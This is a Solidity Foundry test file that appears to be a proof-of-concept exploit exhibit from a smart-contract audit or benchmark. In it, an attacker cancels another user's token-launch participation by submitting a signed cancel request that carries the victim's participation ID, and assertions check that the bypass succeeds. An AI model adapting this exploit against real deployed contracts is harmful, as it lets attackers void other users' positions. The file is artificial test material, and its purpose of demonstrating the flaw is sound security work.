// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "./ExhibitHarness.sol";
import "../Launch.Participate.t.sol";
import "../../src/Types.sol";

contract Exploit_378_L00_r4 is ExhibitHarness {
    address attacker;

    function exploit() internal override {
        attacker = vm.addr(0xA11CE);
        _impact("token_decimals", 18);
        _impact("victim_signature", 1);
        _impact("admin_action", 1);
        _victim(user1);
        _attacker(attacker);
        _protocol(address(launch));
        _measureToken(address(currency));

        _setupVictimParticipation();

        bool ok = _attackerCancel();
        assertTrue(ok, "bypass failed");

        ParticipationInfo memory info = launch.getParticipationInfo(testLaunchParticipationId);
        assertEq(info.tokenAmount, 0, "participation not canceled");
    }

    function _setupVictimParticipation() private {
        _setupLaunchGroup();
        ParticipationRequest memory req = _createParticipationRequest();
        bytes memory sig = _signRequest(abi.encode(req));
        uint256 amount = _getCurrencyAmount(req.launchGroupId, req.currency, req.tokenAmount);
        vm.startPrank(user1);
        currency.approve(address(launch), amount);
        launch.participate(req, sig);
        vm.stopPrank();
    }

    function _attackerCancel() private returns (bool) {
        CancelParticipationRequest memory req = CancelParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: testLaunchParticipationId,
            userId: testUserId,
            userAddress: attacker,
            requestExpiresAt: block.timestamp + 1 hours
        });
        // Request must be signed by a SIGNER_ROLE holder (admin holds it).
        bytes memory sig = _signRequest(abi.encode(req));
        vm.prank(attacker);
        return _bypass(
            "cancel other user's participation",
            address(launch),
            abi.encodeCall(Launch.cancelParticipation, (req, sig))
        );
    }
}

